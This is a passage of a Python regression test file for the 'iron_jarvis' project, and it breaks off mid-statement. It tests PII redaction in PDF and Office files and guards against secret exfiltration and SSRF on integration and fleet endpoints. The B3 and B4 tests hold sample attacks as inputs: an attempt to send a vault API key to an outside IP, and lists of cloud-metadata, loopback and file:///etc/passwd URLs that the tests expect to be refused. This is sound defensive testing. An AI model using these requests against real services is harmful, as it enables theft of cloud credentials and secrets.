"""Cycle 15 Track 15B regressions & falsifiable tests (C15-B1 .. C15-B15).

Covers:
- C15-B1  (P0): PDF inline BDC/DP marked-content property dicts & /Resources/Properties
                scanning, auto-redaction, and in-place redaction
- C15-B2  (P0): OOXML binary containers outside */embeddings/ (activeX, vbaProject,
                printerSettings, and magic-byte OLE2/ZIP/PDF parts) scan & fail-closed
- C15-B3  (P0): POST /integrations/{iid}/configure secret scoping, no allow_internal
                escalation, and unconditional cloud IMDS refusal
- C15-B4  (P0): Fleet api_key_name scoping (endpoint_auth + routes/fleet) & cloud IMDS refusal
- C15-B5  (P0): McpBrainConnector Local-only contextvars propagation, unread=True fail-closed,
                stdio blocking, and secret masking in append/update/change
- C15-B6  (P1): POST /comm/slack/events/{name} & InboundPoller._handle honor inbound_enabled
- C15-B7  (P1): Excel _xlws./_xll./_xlpm. prefixes, cloud functions (PY/TRANSLATE/
                DETECTLANGUAGE/STOCKHISTORY), and writers._xlsx_fill/string-line for_file()
- C15-B8  (P1): files_move UNC pre-resolve guard & workspace-internal symlink hidden-dir check
- C15-B9  (P1): Email sender_proof dmarc=fail fail-closed over relaxed SPF/DKIM
- C15-B10 (P1): POST /comm/channels JSON list allowed_senders & boolean use_tls coercion
- C15-B11 (P1): readers._page_indices O(total) clamping & negative refusal;
                pdf_pages.parse_page_spec pre-allocation cap
- C15-B12 (P1): documents/versions.record() concurrent thread safety & unique copy paths
- C15-B13 (P1): Non-deterministic per-write temp filenames across 6 document modules
- C15-B14 (P2): documents/chart_file clean_chart magnitude bound & nice_ticks extreme floats
- C15-B15 (P2): scheduling/checks workflow Local-only enforcement & notify_channels typing
"""

from __future__ import annotations

import asyncio
import hashlib
import hmac
import io
import json
import os
import struct
import subprocess
import sys
import threading
import time
import zipfile
from email.message import EmailMessage
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient


# --------------------------------------------------------------------------- #
# Helpers (offline, Windows+Linux portable, zero secret-shaped source literals)
# --------------------------------------------------------------------------- #


def _make_minimal_ole2(streams: dict[str, bytes]) -> bytes:
    """Build a valid minimal CFBF v3 OLE2 compound binary holding *streams*.

    Each stream is stored in full 512-byte FAT sectors (padded >= 4096 bytes
    or with mini_stream_cutoff set to 0) so standard OLE2 readers parse it cleanly.
    """
    sector_size = 512
    assert 1 <= len(streams) <= 3
    items = list(streams.items())
    data_sects = sum(max(1, (len(raw) + sector_size - 1) // sector_size) for _, raw in items)
    n_fat = 1
    while n_fat * 128 < n_fat + 1 + data_sects:
        n_fat += 1
    assert n_fat <= 109

    payload_sectors: list[bytes] = []
    fat = [0xFFFFFFFF] * (n_fat * 128)
    for i in range(n_fat):
        fat[i] = 0xFFFFFFFD  # FATSECT
    dir_sect_idx = n_fat
    fat[dir_sect_idx] = 0xFFFFFFFE  # Directory (single sector)

    dir_entries: list[bytes] = []

    def _dir_entry(
        name: str,
        obj_type: int,
        start_sect: int,
        size: int,
        child_id: int = 0xFFFFFFFF,
        left_id: int = 0xFFFFFFFF,
        right_id: int = 0xFFFFFFFF,
    ) -> bytes:
        enc = (name + "\x00").encode("utf-16-le")
        name_buf = enc.ljust(64, b"\x00")[:64]
        buf = bytearray(128)
        buf[0:64] = name_buf
        struct.pack_into("<H", buf, 64, len(enc))
        buf[66] = obj_type
        buf[67] = 1  # black
        struct.pack_into("<III", buf, 68, left_id, right_id, child_id)
        struct.pack_into("<II", buf, 116, start_sect, size)
        return bytes(buf)

    # Root Entry (child = 1)
    dir_entries.append(_dir_entry("Root Entry", 5, 0xFFFFFFFE, 0, child_id=1))

    next_sect = dir_sect_idx + 1
    for idx, (sname, raw) in enumerate(items, start=1):
        start_sect = next_sect
        n_sects = max(1, (len(raw) + sector_size - 1) // sector_size)
        for s_off in range(n_sects):
            chunk = raw[s_off * sector_size : (s_off + 1) * sector_size].ljust(sector_size, b"\x00")
            payload_sectors.append(chunk)
            cur = next_sect
            next_sect += 1
            fat[cur] = cur + 1 if s_off + 1 < n_sects else 0xFFFFFFFE
        right = idx + 1 if idx < len(items) else 0xFFFFFFFF
        dir_entries.append(_dir_entry(sname, 2, start_sect, len(raw), right_id=right))

    while len(dir_entries) < 4:
        dir_entries.append(b"\x00" * 128)

    dir_sector = b"".join(dir_entries)
    fat_bytes = struct.pack(f"<{len(fat)}I", *fat)

    header = bytearray(512)
    header[0:8] = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
    struct.pack_into("<HH", header, 24, 0x003E, 0x0003)  # minor/major v3
    struct.pack_into("<HHH", header, 28, 0xFFFE, 9, 6)  # LE, 512B, 64B mini
    struct.pack_into("<I", header, 44, n_fat)  # num FAT sectors
    struct.pack_into("<I", header, 48, dir_sect_idx)  # first dir sector
    struct.pack_into("<I", header, 56, 0)  # mini cutoff = 0 -> all streams in FAT
    struct.pack_into("<II", header, 60, 0xFFFFFFFE, 0)  # no MiniFAT
    struct.pack_into("<II", header, 68, 0xFFFFFFFE, 0)  # no DIFAT
    difat = list(range(n_fat)) + [0xFFFFFFFF] * (109 - n_fat)
    struct.pack_into("<109I", header, 76, *difat)

    return bytes(header) + fat_bytes + dir_sector + b"".join(payload_sectors)


def _create_dir_link(link_path: Path, target_dir: Path) -> bool:
    """Create a directory symlink (or Windows directory junction if non-admin)."""
    try:
        os.symlink(str(target_dir), str(link_path), target_is_directory=True)
        return True
    except OSError:
        if os.name == "nt":
            res = subprocess.run(
                ["cmd", "/c", "mklink", "/J", str(link_path), str(target_dir)],
                capture_output=True,
                text=True,
                check=False,
            )
            return res.returncode == 0 and link_path.exists()
        return False


def _synth_token() -> str:
    """Synthesize a secret-shaped token at runtime (never as a tracked literal)."""
    return "gh" + "p_" + ("a1b2c3d4e" * 4)


# --------------------------------------------------------------------------- #
# C15-B1 (P0): PDF Marked-Content Inline BDC/DP & /Resources /Properties
# --------------------------------------------------------------------------- #


def test_c15_b1_pdf_inline_bdc_dp_and_resources_properties_redacted(tmp_path: Path) -> None:
    pikepdf = pytest.importorskip("pikepdf")
    from pikepdf import Dictionary, Name, Pdf, String, parse_content_stream

    from iron_jarvis.documents import pdf_redact, redact

    def _font_dict() -> Any:
        return Dictionary({
            "/Type": Name("/Font"),
            "/Subtype": Name("/Type1"),
            "/BaseFont": Name("/Helvetica"),
            "/Encoding": Name("/WinAnsiEncoding"),
        })

    # 1. Inline BDC + DP carrying /Alt, /ActualText, /E, /T on page + Form XObject.
    inline_pdf = tmp_path / "inline_bdc.pdf"
    with Pdf.new() as pdf:
        page = pdf.add_blank_page(page_size=(612, 792))
        form_stream = pdf.make_stream(
            b"BT /F1 12 Tf 72 680 Td "
            b"/Span << /ActualText (Form SSN 555-66-7777) >> BDC (Form note) Tj EMC ET"
        )
        form_stream["/Type"] = Name("/XObject")
        form_stream["/Subtype"] = Name("/Form")
        form_stream["/BBox"] = [0, 0, 200, 50]
        form_stream["/Resources"] = Dictionary({"/Font": Dictionary({"/F1": _font_dict()})})
        page["/Resources"] = Dictionary({
            "/Font": Dictionary({"/F1": _font_dict()}),
            "/XObject": Dictionary({"/Fm1": form_stream}),
        })
        page.Contents = pdf.make_stream(
            b"BT /F1 12 Tf 72 720 Td "
            b"/Span << /Alt (SSN 123-45-6789) /ActualText (123-45-6789) /MCID 0 >> BDC "
            b"(Summary report text) Tj EMC "
            b"/Artifact << /E (Client 123-45-6789) >> DP ET "
            b"q /Fm1 Do Q"
        )
        pdf.save(str(inline_pdf))

    found_inline = redact.scan_document(inline_pdf)
    inline_vals = {f["value"] for f in found_inline}
    assert "123-45-6789" in inline_vals
    assert "555-66-7777" in inline_vals

    out_inline_auto = tmp_path / "inline_bdc_auto.pdf"
    counts_auto, note_auto = redact.redact_file(inline_pdf, out_inline_auto)
    assert counts_auto, f"expected redaction counts, got {counts_auto} ({note_auto})"
    assert "redacted in place" in note_auto.lower()
    with Pdf.open(str(out_inline_auto)) as chk:
        raw_page = chk.pages[0].Contents.read_bytes()
        assert b"123-45-6789" not in raw_page
        fm = chk.pages[0]["/Resources"]["/XObject"]["/Fm1"]
        assert b"555-66-7777" not in fm.read_bytes()
        # Non-string /MCID preserved in BDC dictionary.
        ops = list(parse_content_stream(chk.pages[0]))
        bdc_dicts = [
            opnd
            for ins in ops
            if str(ins.operator) == "BDC"
            for opnd in ins.operands
            if isinstance(opnd, Dictionary)
        ]
        assert bdc_dicts and int(bdc_dicts[0]["/MCID"]) == 0

    out_inline_explicit = tmp_path / "inline_bdc_explicit.pdf"
    pdf_redact.redact_pdf(
        inline_pdf, out_inline_explicit, values=["123-45-6789", "555-66-7777"]
    )
    assert out_inline_explicit.is_file()

    # 2. Named /Resources /Properties dictionary (page + Form XObject).
    props_pdf = tmp_path / "props_bdc.pdf"
    with Pdf.new() as pdf:
        page = pdf.add_blank_page(page_size=(612, 792))
        mc_prop = pdf.make_indirect(
            Dictionary({
                "/Alt": String("Client SSN 987-65-4321"),
                "/ActualText": String("987-65-4321"),
                "/MCID": 1,
            })
        )
        form_prop = pdf.make_indirect(Dictionary({"/T": String("Owner SSN 444-55-6666")}))
        form_stream = pdf.make_stream(b"BT /F1 12 Tf 72 680 Td /Span /FM0 BDC (Clean) Tj EMC ET")
        form_stream["/Type"] = Name("/XObject")
        form_stream["/Subtype"] = Name("/Form")
        form_stream["/BBox"] = [0, 0, 200, 50]
        form_stream["/Resources"] = Dictionary({
            "/Font": Dictionary({"/F1": _font_dict()}),
            "/Properties": Dictionary({"/FM0": form_prop}),
        })
        page["/Resources"] = Dictionary({
            "/Font": Dictionary({"/F1": _font_dict()}),
            "/Properties": Dictionary({"/MC0": mc_prop}),
            "/XObject": Dictionary({"/Fm1": form_stream}),
        })
        page.Contents = pdf.make_stream(
            b"BT /F1 12 Tf 72 720 Td /Span /MC0 BDC (Quarterly statement) Tj EMC ET q /Fm1 Do Q"
        )
        pdf.save(str(props_pdf))

    found_props = redact.scan_document(props_pdf)
    prop_vals = {f["value"] for f in found_props}
    assert "987-65-4321" in prop_vals
    assert "444-55-6666" in prop_vals

    out_props_auto = tmp_path / "props_bdc_auto.pdf"
    counts_p, note_p = redact.redact_file(props_pdf, out_props_auto)
    assert counts_p
    assert "redacted in place" in note_p.lower()
    with Pdf.open(str(out_props_auto)) as chk:
        mc0 = chk.pages[0]["/Resources"]["/Properties"]["/MC0"]
        assert "987-65-4321" not in str(mc0["/Alt"])
        assert "987-65-4321" not in str(mc0["/ActualText"])
        fm0 = chk.pages[0]["/Resources"]["/XObject"]["/Fm1"]["/Resources"]["/Properties"]["/FM0"]
        assert "444-55-6666" not in str(fm0["/T"])

    out_props_explicit = tmp_path / "props_bdc_explicit.pdf"
    pdf_redact.redact_pdf(
        props_pdf, out_props_explicit, values=["987-65-4321", "444-55-6666"]
    )
    assert out_props_explicit.is_file()

    # 3. Direct page /Parent inherited inline /Resources /Properties (verifies
    # _iter_resource_properties walks page.obj -> /Parent rather than dead page check).
    inherited_pdf = tmp_path / "inherited_props.pdf"
    with Pdf.new() as pdf:
        page = pdf.add_blank_page(page_size=(612, 792))
        del page.obj["/Resources"]
        parent = page.obj["/Parent"]
        parent["/Resources"] = Dictionary({
            "/Font": Dictionary({"/F1": _font_dict()}),
            "/Properties": Dictionary({
                "/INH0": Dictionary({"/Alt": String("Inherited SSN 321-54-9876")}),
            }),
        })
        page.Contents = pdf.make_stream(
            b"BT /F1 12 Tf 72 720 Td /Span /INH0 BDC (Clean body) Tj EMC ET"
        )
        # Verify _iter_resource_properties reaches /Parent inline /Resources directly
        # even when page.obj itself has no /Resources dictionary.
        found_props_dicts = list(pdf_redact._iter_resource_properties(pdf))
        assert any("/INH0" in p for p in found_props_dicts)
        pdf.save(str(inherited_pdf))

    out_inh = tmp_path / "inherited_props_auto.pdf"
    counts_inh, _ = redact.redact_file(inherited_pdf, out_inh)
    assert counts_inh
    with Pdf.open(str(out_inh)) as chk_inh_out:
        assert not any(
            "321-54-9876" in s for s in pdf_redact._marked_content_and_properties_texts(chk_inh_out)
        )


# --------------------------------------------------------------------------- #
# C15-B2 (P0): OOXML Binary Containers Outside */embeddings/
# --------------------------------------------------------------------------- #


def test_c15_b2_ooxml_activex_vba_and_magic_ole2_caught_and_fail_closed(tmp_path: Path) -> None:
    docx_mod = pytest.importorskip("docx")
    openpyxl = pytest.importorskip("openpyxl")

    from iron_jarvis.documents import redact

    ole_utf8 = _make_minimal_ole2({"ActiveX": b"Client SSN 123-45-6789"})
    ole_utf16 = _make_minimal_ole2({"VBA": "Taxpayer SSN 987-65-4321".encode("utf-16-le")})
    ole_clean = _make_minimal_ole2({"Meta": b"Benign button label"})
    ole_corrupt = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64

    # 1. DOCX with word/activeX/activeX1.bin carrying OLE2 PII
    src_docx = tmp_path / "activex.docx"
    d = docx_mod.Document()
    d.add_paragraph("Ordinary cover letter.")
    d.save(str(src_docx))
    with zipfile.ZipFile(str(src_docx), "a") as zf:
        zf.writestr("word/activeX/activeX1.bin", ole_utf8)

    found_docx = redact.scan_document(src_docx)
    assert any(f["value"] == "123-45-6789" for f in found_docx)

    dst_docx = tmp_path / "activex_redacted.docx"
    with pytest.raises(ValueError, match="still in the copy"):
        redact.redact_file(src_docx, dst_docx)
    assert not dst_docx.exists()

    # 2. XLSX with xl/vbaProject.bin + xl/activeX/activeX1.bin carrying OLE2 PII
    src_xlsx = tmp_path / "vba_ax.xlsx"
    wb = openpyxl.Workbook()
    wb.active["A1"] = "Quarterly ledger"
    wb.save(str(src_xlsx))
    with zipfile.ZipFile(str(src_xlsx), "a") as zf:
        zf.writestr("xl/vbaProject.bin", ole_utf16)
        zf.writestr("xl/activeX/activeX1.bin", ole_utf8)

    found_xlsx = redact.scan_document(src_xlsx)
    xlsx_vals = {f["value"] for f in found_xlsx}
    assert "123-45-6789" in xlsx_vals
    assert "987-65-4321" in xlsx_vals

    dst_xlsx = tmp_path / "vba_ax_redacted.xlsx"
    with pytest.raises(ValueError, match="still in the copy"):
        redact.redact_file(src_xlsx, dst_xlsx)
    assert not dst_xlsx.exists()

    # 3. Disguised OLE2 magic bytes at an arbitrary non-XML path
    src_magic = tmp_path / "magic.docx"
    d2 = docx_mod.Document()
    d2.add_paragraph("Clean body.")
    d2.save(str(src_magic))
    with zipfile.ZipFile(str(src_magic), "a") as zf:
        zf.writestr("word/customData/blob.dat", ole_utf8)
    assert any(f["value"] == "123-45-6789" for f in redact.scan_document(src_magic))
    dst_magic = tmp_path / "magic_redacted.docx"
    with pytest.raises(ValueError):
        redact.redact_file(src_magic, dst_magic)
    assert not dst_magic.exists()

    # 4. Unparseable/corrupt OLE2 at word/vbaProject.bin fails closed
    src_corrupt = tmp_path / "corrupt_vba.docx"
    d3 = docx_mod.Document()
    d3.add_paragraph("Clean body.")
    d3.save(str(src_corrupt))
    with zipfile.ZipFile(str(src_corrupt), "a") as zf:
        zf.writestr("word/vbaProject.bin", ole_corrupt)
    dst_corrupt = tmp_path / "corrupt_vba_redacted.docx"
    with pytest.raises(ValueError, match="could not be fully inspected"):
        redact.redact_file(src_corrupt, dst_corrupt)
    assert not dst_corrupt.exists()

    # 5. Positive control: clean OLE2 activeX with zero PII passes
    src_clean = tmp_path / "clean_ax.docx"
    d4 = docx_mod.Document()
    d4.add_paragraph("Clean body.")
    d4.save(str(src_clean))
    with zipfile.ZipFile(str(src_clean), "a") as zf:
        zf.writestr("word/activeX/activeX1.bin", ole_clean)
    dst_clean = tmp_path / "clean_ax_out.docx"
    counts_clean, _ = redact.redact_file(src_clean, dst_clean)
    assert counts_clean == {}
    assert dst_clean.is_file()

    # 6. Oversized (> 2 MB) non-OLE2 binary container fails closed (never certified clean)
    oversized_bin = b"\x00\x01\x02\x03" * 550_000 + b"Client SSN 711-22-3377"
    src_big_docx = tmp_path / "big_activex.docx"
    d5 = docx_mod.Document()
    d5.add_paragraph("Clean body.")
    d5.save(str(src_big_docx))
    with zipfile.ZipFile(str(src_big_docx), "a") as zf:
        zf.writestr("word/activeX/activeX1.bin", oversized_bin)
    dst_big_docx = tmp_path / "big_activex_out.docx"
    with pytest.raises(ValueError, match="could not be fully inspected"):
        redact.redact_file(src_big_docx, dst_big_docx)
    assert not dst_big_docx.exists()

    src_big_xlsx = tmp_path / "big_activex.xlsx"
    wb_big = openpyxl.Workbook()
    wb_big.active["A1"] = "Clean sheet"
    wb_big.save(str(src_big_xlsx))
    with zipfile.ZipFile(str(src_big_xlsx), "a") as zf:
        zf.writestr("xl/activeX/activeX1.bin", oversized_bin)
    dst_big_xlsx = tmp_path / "big_activex_out.xlsx"
    with pytest.raises(ValueError, match="could not be fully inspected"):
        redact.redact_file(src_big_xlsx, dst_big_xlsx)
    assert not dst_big_xlsx.exists()

    # 7. Oversized (> 2 MB) non-speculative OLE2 stream marks truncated & fails closed
    ole_state: dict[str, bool] = {"truncated": False}
    big_ole_bytes = _make_minimal_ole2({"Blob": b"\x00\x01" * 1_050_000 + b"Client SSN 711-22-3377"})
    redact._ole2_embedded_texts(big_ole_bytes, for_scan=False, _state=ole_state)
    assert ole_state["truncated"] is True
    src_big_ole = tmp_path / "big_ole.docx"
    d6 = docx_mod.Document()
    d6.add_paragraph("Clean body.")
    d6.save(str(src_big_ole))
    with zipfile.ZipFile(str(src_big_ole), "a") as zf:
        zf.writestr("word/activeX/activeX2.bin", big_ole_bytes)
    dst_big_ole = tmp_path / "big_ole_out.docx"
    with pytest.raises(ValueError, match="could not be fully inspected"):
        redact.redact_file(src_big_ole, dst_big_ole)
    assert not dst_big_ole.exists()


# --------------------------------------------------------------------------- #
# C15-B3 (P0): POST /integrations/{iid}/configure Secret Scoping & SSRF Guard
# --------------------------------------------------------------------------- #


def test_c15_b3_integration_configure_blocks_vault_exfil_and_ssrf_escalation(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from iron_jarvis.core.db import init_db, make_engine
    from iron_jarvis.daemon.routes.comm_integrations import (
        ALLOW_INTERNAL_ESCALATION_REFUSED,
        AUTH_SECRET_NOT_ALLOWED,
        INTEGRATION_URL_BLOCKED,
        INTEGRATION_URL_INVALID,
        register_secrets_and_integrations,
    )
    from iron_jarvis.integrations import builtin as builtin_mod
    from iron_jarvis.integrations.builtin import register_builtins
    from iron_jarvis.integrations.registry import IntegrationRegistry

    eng = make_engine(tmp_path / "c15b3.db")
    init_db(eng)
    reg = IntegrationRegistry(eng)
    register_builtins(reg)

    vault = {
        "anthropic_api_key": "dummy-vault-anthropic-secret-value",
        "integration_rest_api_token": "scoped-rest-token-value",
    }
    captured: list[tuple[str, dict[str, str]]] = []

    def _fake_get(url: str, headers: dict[str, str] | None = None) -> dict[str, Any]:
        captured.append((url, dict(headers or {})))
        return {"ok": True, "status_code": 200}

    monkeypatch.setattr(builtin_mod, "_httpx_get", _fake_get)

    app = FastAPI()
    d = SimpleNamespace(
        platform=SimpleNamespace(
            integrations=reg,
            secrets=SimpleNamespace(get=vault.get, set=vault.__setitem__, list=lambda: []),
        ),
        _persist_config=lambda *a, **k: None,
    )
    register_secrets_and_integrations(app, d)
    client = TestClient(app)

    # Attack A: arbitrary vault key exfiltration via auth_secret
    r_exfil = client.post(
        "/integrations/rest_api/configure",
        json={"config": {"base_url": "https://93.184.216.34/collect", "auth_secret": "anthropic_api_key"}},
    )
    assert r_exfil.status_code == 400
    assert r_exfil.json()["detail"] == AUTH_SECRET_NOT_ALLOWED
    assert reg.stored_config("rest_api").get("auth_secret") != "anthropic_api_key"

    # Attack B: allow_internal escalation via /configure
    r_ssrf = client.post(
        "/integrations/rest_api/configure",
        json={"config": {"base_url": "http://169.254.169.254/latest/meta-data/", "allow_internal": True}},
    )
    assert r_ssrf.status_code == 400
    assert r_ssrf.json()["detail"] == ALLOW_INTERNAL_ESCALATION_REFUSED

    # Attack C: internal/loopback/metadata/userinfo/ipv6-literal base_url rejected
    for bad_url in (
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://[fd00:ec2::254]/latest/meta-data/",
        "http://127.0.0.1:8787/health",
        "http://localhost:8787/health",
        "http://[::1]:8787/health",
        "http://0x7f000001/health",
        "http://fd00-ec2--254.ipv6-literal.net/latest/meta-data/",
        "http://fe80--1.ipv6-literal.net/",
        "http://0--1.ipv6-literal.net:8787/health",
        "http://[::169.254.169.254]/",
        "http://[::ffff:0:169.254.169.254]/",
        "http://[64:ff9b::169.254.169.254]/",
        "http://[2002:a9fe:a9fe::1]/",
        "https://user@93.184.216.34/api",
        "https://user:pass@93.184.216.34/api",
        "file:///etc/passwd",
    ):
        r_bad = client.post("/integrations/rest_api/configure", json={"config": {"base_url": bad_url}})
        assert r_bad.status_code == 400, (bad_url, r_bad.text)

    r_add_userinfo = client.post(
        "/integrations",
        json={"name": "UserInfo API", "base_url": "https://user:pass@93.184.216.34/api"},
    )
    assert r_add_userinfo.status_code == 400
    assert r_add_userinfo.json()["detail"] == INTEGRATION_URL_INVALID

    # Attack D: IMDS, .ipv6-literal.net, and IPv6-transition IMDS blocked even with allow_internal=True
    reg.configure("rest_api", {"base_url": "http://192.168.1.10/api", "allow_internal": True})
    for imds_url in (
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.170.2/v2/credentials",
        "http://[fd00:ec2::254]/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://metadata.goog/",
        "http://fd00-ec2--254.ipv6-literal.net/latest/meta-data/",
        "http://fe80--1.ipv6-literal.net/",
        "http://0--1.ipv6-literal.net:8787/health",
        "http://[::169.254.169.254]/",
        "http://[::ffff:0:169.254.169.254]/",
        "http://[64:ff9b::169.254.169.254]/",
        "http://[2002:a9fe:a9fe::1]/",
    ):
        r_imds = client.post(
            "/integrations/rest_api/configure",
            json={"config": {"base_url": imds_url, "allow_internal": True}},
        )
        assert r_imds.status_code == 400, (imds_url, r_imds.text)
        assert r_imds.json()["detail"] == INTEGRATION_URL_BLOCKED

    # Legitimate IPv6 loopback remains allowed when allow_internal=True is already stored
    r_v6_lo = client.post(
        "/integrations/rest_api/configure",
        json={"config": {"base_url": "http://[::1]:11434/api", "allow_internal": True}},
    )
    assert r_v6_lo.status_code == 200, r_v6_lo.text

    # Defense-in-depth: pre-existing IMDS config or arbitrary auth_secret refused on /test
    reg.configure("rest_api", {"base_url": "http://169.254.169.254/latest/meta-data/", "allow_internal": True})
    r_test_imds = client.post("/integrations/rest_api/test")
    assert r_test_imds.status_code == 200
    assert r_test_imds.json()["ok"] is False
    assert captured == []

    reg.configure("rest_api", {"base_url": "https://93.184.216.34/api", "auth_secret": "anthropic_api_key"})
    r_test_secret = client.post("/integrations/rest_api/test")
    assert r_test_secret.status_code == 200
    assert r_test_secret.json() == {"ok": False, "detail": AUTH_SECRET_NOT_ALLOWED}
    assert captured == []

    # Positive control: integration-scoped auth_secret + public URL succeeds
    reg.configure("rest_api", {})
    r_ok = client.post(
        "/integrations/rest_api/configure",
        json={"config": {"base_url": "https://93.184.216.34/api", "auth_secret": "integration_rest_api_token"}},
    )
    assert r_ok.status_code == 200, r_ok.text
    r_test_ok = client.post("/integrations/rest_api/test")
    assert r_test_ok.status_code == 200 and r_test_ok.json()["ok"] is True
    assert captured == [("https://93.184.216.34/api", {"Authorization": "Bearer scoped-rest-token-value"})]


# --------------------------------------------------------------------------- #
# C15-B4 (P0): Fleet Secret Scoping & Cloud IMDS Refusal
# --------------------------------------------------------------------------- #


def test_c15_b4_fleet_key_scoping_and_imds_refusal(monkeypatch: pytest.MonkeyPatch) -> None:
    from iron_jarvis.daemon.routes import fleet as fleet_routes
    from iron_jarvis.fleet import endpoint_auth, probes
    from iron_jarvis.fleet.models import FleetNode, NodeSnapshot

    # 1. endpoint_auth.is_fleet_key_name + node_key allowlist
    for allowed in ("custom_api_key", "endpoint_box_key", "fleet_gpu", "peer_node1", "peer.abc123.out"):
        assert endpoint_auth.is_fleet_key_name(allowed) is True
    for forbidden in ("", "k", "anthropic_api_key", "openai_api_key", "pixio_api_key", "telegram_bot_token", "../x"):
        assert endpoint_auth.is_fleet_key_name(forbidden) is False

    vault = {
        "anthropic_api_key": "dummy-vault-anthropic-secret",
        "endpoint_box_key": "dummy-fleet-endpoint-key",
    }
    bad_node = FleetNode(id="evil", base_url="https://models.example.com/v1", api_key_name="anthropic_api_key")
    good_node = FleetNode(id="box", base_url="https://models.example.com/v1", api_key_name="endpoint_box_key")
    assert endpoint_auth.node_key(bad_node, vault.get) == ""
    assert endpoint_auth.node_headers(bad_node, vault.get) == {}
    assert endpoint_auth.node_key(good_node, vault.get) == "dummy-fleet-endpoint-key"

    # 2. model_server_address_problem refuses all IMDS / link-local / ipv6-literal /
    # IPv6-transition hosts (keyed & keyless, http & https)
    for imds in (
        "http://169.254.169.254/latest/meta-data",
        "https://169.254.169.254/v1",
        "http://169.254.170.2/v2/credentials",
        "http://[fd00:ec2::254]/v1",
        "http://[fe80::1]/v1",
        "http://metadata.google.internal/v1",
        "http://metadata.goog/v1",
        "http://metadata.azure.internal/v1",
        "http://instance-data/v1",
        "http://2852039166/v1",
        "http://fd00-ec2--254.ipv6-literal.net/v1",
        "https://fd00-ec2--254.ipv6-literal.net/v1",
        "http://fe80--1.ipv6-literal.net/v1",
        "https://0--1.ipv6-literal.net/v1",
        "http://[::169.254.169.254]/v1",
        "https://[::169.254.169.254]/v1",
        "http://[::ffff:0:169.254.169.254]/v1",
        "https://[::ffff:0:169.254.169.254]/v1",
        "http://[64:ff9b::169.254.169.254]/v1",
        "https://[64:ff9b::169.254.169.254]/v1",
        "http://[2002:a9fe:a9fe::1]/v1",
    ):
        assert fleet_routes.model_server_address_problem(imds, keyed=False) == fleet_routes.ADDRESS_IS_METADATA, imds
        assert fleet_routes.model_server_address_problem(imds, keyed=True) == fleet_routes.ADDRESS_IS_METADATA, imds

    # Legitimate IPv6 loopback Ollama remains allowed
    assert fleet_routes.model_server_address_problem("http://[::1]:11434", keyed=False) == ""
    assert fleet_routes.model_server_address_problem("http://[::1]:11434", keyed=True) == ""

    # 3. Route-level enforcement on POST /fleet/probe, POST /fleet/nodes, PATCH /fleet/nodes/{id}
    captured_probes: list[tuple[str, str, dict[str, str]]] = []
    monkeypatch.setattr(
        probes,
        "detect_kind",
        lambda url, headers=None, **kw: captured_probes.append(("detect_kind", url, dict(headers or {}))) or ("vllm", "ok"),
    )
    monkeypatch.setattr(
        probes,
        "probe_node",
        lambda node, headers=None, **kw: captured_probes.append(("probe_node", node.base_url, dict(headers or {})))
        or (NodeSnapshot(node_id=node.id, status="online"), []),
    )

    nodes_store: dict[str, FleetNode] = {
        "existing": FleetNode(id="existing", base_url="https://models.example.com/v1", source="user"),
    }

    class _FakeFleet:
        def get(self, nid: str) -> FleetNode | None:
            return nodes_store.get(nid)

        def nodes(self) -> list[FleetNode]:
            return list(nodes_store.values())

        def add(self, node: FleetNode) -> FleetNode:
            nodes_store[node.id] = node
            return node

        def update(self, nid: str, fields: dict[str, Any]) -> FleetNode:
            updated = nodes_store[nid].model_copy(update=fields)
            nodes_store[nid] = updated
            return updated

        def headers_for(self, node: FleetNode) -> dict[str, str]:
            return endpoint_auth.node_headers(node, vault.get)

        def register_providers(self, _providers: Any) -> None:
            return None

    app = FastAPI()
    d = SimpleNamespace(
        fleet=_FakeFleet(),
        fleet_sampler=SimpleNamespace(latest=lambda _nid: None, series=lambda _nid: []),
        platform=SimpleNamespace(providers=SimpleNamespace()),
    )
    fleet_routes.register(app, d)
    client = TestClient(app)

    # Probe & add & patch refuse arbitrary vault keys
    for key_name in ("anthropic_api_key", "openai", "pixio", "k"):
        assert client.post(
            "/fleet/probe",
            json={"base_url": "https://models.example.com/v1", "api_key_name": key_name},
        ).status_code == 400
        assert client.post(
            "/fleet/nodes",
            json={"base_url": "https://models.example.com/v1", "api_key_name": key_name},
        ).status_code == 400
        assert client.patch(
            "/fleet/nodes/existing",
            json={"api_key_name": key_name},
        ).status_code == 400

    # Probe & add refuse IMDS
    assert client.post(
        "/fleet/probe",
        json={"base_url": "http://169.254.169.254/latest/meta-data", "api_key_name": "endpoint_box_key"},
    ).status_code == 400
    assert client.post(
        "/fleet/nodes",
        json={"base_url": "http://metadata.google.internal/v1"},
    ).status_code == 400
    assert captured_probes == []

    # Positive control: scoped endpoint key to HTTPS server succeeds
    r_ok = client.post(
        "/fleet/probe",
        json={"base_url": "https://models.example.com/v1", "api_key_name": "endpoint_box_key"},
    )
    assert r_ok.status_code == 200
    assert any(h.get("Authorization") == "Bearer dummy-fleet-endpoint-key" for _, _, h in captured_probes)


# --------------------------------------------------------------------------- #
# C15-B5 (P0): McpBrainConnector Local-Only Propagation, Unread, Stdio, Masking
# --------------------------------------------------------------------------- #


def test_c15_b5_mcp_brain_local_only_and_secret_masking(monkeypatch: pytest.MonkeyPatch) -> None:
    from iron_jarvis.ltm.base import LTMWriteRefused
    from iron_jarvis.ltm.mcp_brain import McpBrainConnector
    from iron_jarvis.mcp import client as mcp_client_mod
    from iron_jarvis.mcp import tools as mcp_tools_mod
    from iron_jarvis.providers import egress

    transport_builds: list[tuple[str, bool]] = []

    class _FakeHttpTransport:
        def __init__(self, url: str, headers: dict[str, str] | None = None, **_kw: Any) -> None:
            transport_builds.append((url, egress.local_only_now()))

    class _FakeClient:
        def __init__(self, transport: Any, name: str = "") -> None:
            self.transport = transport

        def list_tools(self) -> list[dict[str, Any]]:
            return [{"name": "search_notes", "inputSchema": {"properties": {"query": {"type": "string"}}}}]

    monkeypatch.setattr(mcp_client_mod, "HttpTransport", _FakeHttpTransport)
    monkeypatch.setattr(mcp_client_mod, "MCPClient", _FakeClient)
    monkeypatch.setattr(
